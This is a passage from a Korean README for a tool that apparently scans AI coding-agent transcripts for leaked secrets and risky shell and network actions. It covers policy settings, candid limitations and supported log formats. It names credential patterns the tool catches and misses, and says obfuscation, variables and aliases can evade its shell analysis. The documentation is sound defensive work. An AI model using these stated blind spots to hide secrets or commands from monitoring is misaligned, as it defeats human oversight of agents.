  `min_severity` 인자가 그 위에 적용됩니다.
- **정책**: `.agent-soc.toml`에서 `workspace`, `allow_write`, `allow_domains`,
  `disable_rules`, `severity_overrides`, `min_severity`를 설정합니다.

### 한계 (과장 금지)

- 정규식 기반 시크릿 탐지는 알려진 형식과, `dbPassword`·`--api-key`·
  `curl -u user:...`처럼 이름으로 자격증명임을 알 수 있는 값만 잡습니다. 새로운
  형식·다른 이름·부분 값·인코딩된 값은 놓칠 수 있습니다. `mysql -p...`와
  `sshpass -p`처럼 흔한 명령의 비밀번호 옵션은 잡지만, `zip -P`처럼 놓치는 것도
  있습니다. `token = getToken()`처럼 값이 코드·경로·안내문으로
  읽히면 보고하지 않으므로, 단어로만 된 토큰이나 비밀번호도 놓칠 수 있습니다.
  `token = os.getenv("API_TOKEN", "...")`처럼 코드 안에 있는 문자열은 무작위로
  보일 때만 보고합니다.
- 셸 명령 분석은 구문 휴리스틱이며 실제 셸 파서가 아닙니다. 난독화, 변수,
  스크립트, 서브프로세스, 별칭은 우회할 수 있고 오탐도 가능합니다.
- 네트워크 규칙은 명령/URL 패턴만 보며 실제 패킷 전송이나 HTTPS 본문 내용을
  확인하지 않습니다.
- 작업 범위는 트랜스크립트의 `cwd` 또는 `--workspace`로 추정하므로, 저장소 밖의
  정상 작업도 탐지될 수 있습니다.
- 트랜스크립트는 불완전하거나 수정될 수 있으며, **탐지 결과가 없다고 해서 세션이
  안전했다는 뜻은 아닙니다.**
- **설정 검토(`config-audit`)는 별도의 읽기 전용 휴리스틱입니다.** stdin이나 명시한
  `SKILL.md`/MCP JSON 파일을 검토하고, `config-audit local`은 알려진 로컬 에이전트
  설정 파일(Claude Code, Codex, Gemini CLI, OpenCode, Cursor)을 읽기만 합니다.
  YAML/전체 스키마 검증, 실제 권한·노출 판단, 서버 실행이나 네트워크 접속은 하지
  않습니다. 플래그와 플래그 없음은 위험·안전의 증거가 아닙니다.
- CLI `scan`과 MCP `scan_transcript`에 Codex `.jsonl`, `.jsonl.zst` 또는
  OpenCode SQLite(`.db`, `.sqlite`, `.sqlite3`) 경로를 지정할 수 있습니다.
  Codex의 `exec` 스크립트는 Codex가 기록한 명령, 파일 변경, MCP 호출로 나누어
  표시합니다. 옛 버전의 기록과 서브에이전트 파일에 복사된 부모 기록에는 이 정보가
  없으므로 스크립트가 출력한 텍스트에서 비밀값만 검사합니다. 사용자가 직접 입력한
  명령은 포함하지 않습니다.
  포크된 Codex 서브에이전트 파일은 부모 기록의 복사본으로 시작합니다. 이 호출들은
  부모의 세션 ID를 유지하며, 부모 파일을 함께 스캔하면 부모 파일에서만 보고합니다.
  일반 디렉터리 스캔(`scan <dir>`)은 JSONL, JSONL.zst와 `opencode.db`를 찾습니다.
  `scan --latest`와 MCP `scan_latest`는 `--source`(`claude-code` 기본, `codex`,
  `opencode`, `all`) 및 `--claude-dir`/`--codex-dir`/`--opencode-db`를 지원합니다.
  `agent-soc sessions --source all --search rollout`으로 Claude Code, Codex,
  OpenCode 경로를 대소문자 구분 없이 검색하며, `opencode`는
  `$XDG_DATA_HOME/opencode/opencode.db` 또는 `~/.local/share/opencode/opencode.db`
  (및 `--opencode-db`에 지정한 백업 파일/디렉터리)를 탐색합니다.
  WAL/저널이 있는 라이브 OpenCode DB는 `mode=ro`로 읽기 전용 조회하며(동시 쓰기
  경합 가능 경고를 1회 표시), 사이드카가 없는 백업은 `immutable=1`로 엽니다.
  레거시 `session`/`part` 테이블과 최신 OpenCode의
  `session_v2`/`session_message`/`session_part` 테이블을 모두 파싱하며,
  증거 줄 번호는 `part.rowid`(레거시) 또는 `session_part.rowid`(v2)입니다.
  알 수 없는 이벤트는 건너뛸 수 있고 중첩 셸과 heredoc의 리다이렉트 판별에는
  한계가 있습니다.

남은 작업은 [Roadmap](#roadmap)에 예시와 함께 적어 두었습니다.
경쟁 도구 조사, 빈 틈(웨지), 세션 로그 형식 조사, 배포 채널 논의는
[`docs/RESEARCH.md`](https://github.com/cynkai/agent-soc/blob/main/docs/RESEARCH.md)에 정리되어 있습니다.
